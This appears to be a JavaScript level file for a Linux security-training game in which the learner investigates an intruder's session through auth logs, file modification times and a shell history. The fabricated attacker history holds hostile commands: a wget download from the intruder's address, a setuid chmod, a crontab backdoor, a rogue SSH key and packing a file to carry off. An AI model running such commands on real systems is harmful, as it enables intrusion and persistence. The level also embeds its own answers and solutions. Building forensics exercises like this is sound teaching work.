import { word } from '../../lib.js';
import { breachCase, authLog, backdoors, backupHome, exfil, AUTHLOG, HOME, UID, CRONTAB, DB, DESK_PORT } from './case.js';

const HIST = `${HOME}/.ash_history`;
// what the session touched, and things next to them that it did not
const NOISE = ['backup.sh', 'approved_keys', '.profile', 'cron.log', 'messages', 'auth.log', 'suid.baseline'];

function history(c) {
  return [
    'id', 'uname -a', 'sudo -l', 'cd /tmp',
    `sudo wget -q -O ${c.suid} http://${c.ip}/s`,
    `sudo chmod 4755 ${c.suid}`,
    `sudo sh -c 'echo "${c.evil}" >> ${CRONTAB}'`,
    `echo "${c.rogue}" >> ~/.ssh/authorized_keys`,
    'mkdir notes; cp /mnt/nas/notes.txt notes/',
    `tar czf ~/.cache/db -C /tmp notes`,
    'rm -rf /tmp/notes', 'exit',
  ].join('\n') + '\n';
}

export default {
  id: 'trail', title: 'Footprints', icon: 'steps', tier: 3, requires: ['triage'],
  blurb: 'The intruder from the finale logged in again today. Find out when, and what it touched while it was here.',
  skills: ['read a session out of a log', 'find files by modification time', 'reconstruct what an account did'],
  setup: async (code, now) => {
    const c = breachCase(code, now), nowS = Math.floor(now / 1000);
    return {
      files: [
        { path: AUTHLOG, owner: 0, mode: 0o644, mtime: -300, text: authLog(c, nowS) },
        { path: '/var/log/training/messages', owner: 0, mode: 0o644, mtime: c.login - nowS - 2400, text: 'syslogd started: BusyBox v1.36.1\n' },
        { path: '/var/log/training/cron.log', owner: 0, mode: 0o644, mtime: -120, text: 'crond: USER root pid 412 cmd /usr/local/bin/backup.sh\n' },
        ...backdoors(c),
        await exfil(c),
        { path: HIST, owner: UID, mode: 0o600, mtime: c.touched[HIST], text: history(c) },
        ...backupHome(),
      ],
      services: [{ port: DESK_PORT, title: 'INCIDENT DESK', intro: 'Three questions about the session. One answer per line.',
        questions: [
          { ask: 'Q1: Which account did the intruder log in as?', answer: c.account },
          { ask: 'Q2: It downloaded a program. Where did it put it? (full path)', answer: c.suid },
          { ask: 'Q3: Which file did it pack up to take away? (full path)', answer: [DB, `~backup/.cache/db`] },
        ],
        done: 'All three correct. That file is the next thing to look at.' }],
    };
  },
  quests: [
    { id: 'session', title: 'The session',
      intro: `The address that broke in during the finale is back. \`${AUTHLOG}\` holds today's logins.`,
      goal: 'Find when the intruder\'s session today began, and when it ended.',
      try: `grep backup ${AUTHLOG}`,
      hints: ['You know the account from the finale. sshd writes a `session opened` line when someone logs in and a `session closed` line when they leave.',
        'Search the log for the account name: the Accepted line, the opened line and the closed line are all there.'],
      learn: 'Opened and closed lines bracket a session. Anything the account changed on disk happened between those two times.',
      par: 2, check: (s) => s.saw(/session opened for user backup/) && s.saw(/session closed for user backup/) },
    { id: 'touched', title: 'What it touched',
      goal: 'List every file on the system that was modified during that session, and nothing else.',
      try: 'touch -d "YYYY-MM-DD HH:MM:SS" /tmp/a; touch -d "YYYY-MM-DD HH:MM:SS" /tmp/b; sudo find / -newer /tmp/a ! -newer /tmp/b -type f 2>/dev/null',
      solve: (run) => {
        const c = breachCase(run.code, run.now);
        const iso = (t) => new Date(t * 1000).toISOString().slice(0, 19).replace('T', ' ');
        return [`touch -d "${iso(c.login)}" /tmp/a; touch -d "${iso(c.logout)}" /tmp/b; sudo find / -newer /tmp/a ! -newer /tmp/b -type f 2>/dev/null\n`, { wait: 5000 }];
      },
      hints: ['`find` can compare modification times: `-newer FILE` matches files changed after FILE was. `!` in front of a test turns it around.',
        '`touch -d "2026-12-04 03:07:00" /tmp/a` makes a file with exactly that time. Make one for the start and one for the end of the session. The year is in `date`. Some directories are closed to you: search as root.'],
      learn: 'Two marker files and `find -newer` give you a time window. Five files changed while the intruder was here: a program, root\'s crontab, an SSH key file, an archive and its shell history.',
      par: 3, parTime: 240,
      check: (s, mem, run) => {
        const c = breachCase(run.code, run.now);
        const want = Object.keys(c.touched).map(p => p === CRONTAB ? /crontabs\/root(\s|$)/ : word(p.split('/').pop()));
        return s.block(want, NOISE.map(word));
      } },
    { id: 'desk', title: 'Debrief',
      intro: `An incident desk listens on UDP port ${DESK_PORT} of this machine. It wants three answers about the session.`,
      goal: 'Answer all three of the desk\'s questions.',
      try: `sudo cat ${HOME}/.ash_history; nc -u 127.0.0.1 ${DESK_PORT}`,
      solve: (run) => {
        const c = breachCase(run.code, run.now);
        return [`nc -u 127.0.0.1 ${DESK_PORT}\n`, { wait: 800 }, ...['help', c.account, c.suid, DB].flatMap(x => [x + '\n', { wait: 800 }]), '\x03'];
      },
      hints: ['Talk to the desk the way you talked to the finale\'s console. Every shell keeps a history file in its home.',
        `The intruder's history is \`${HOME}/.ash_history\`. It is not yours to read: use sudo.`],
      learn: `A shell history is a confession: it shows the download, the new cron job, the extra SSH key and the archive. The next chapters deal with each of them.`,
      par: 3, parTime: 240,
      check: (s) => s.svc(DESK_PORT).done },
  ],
};
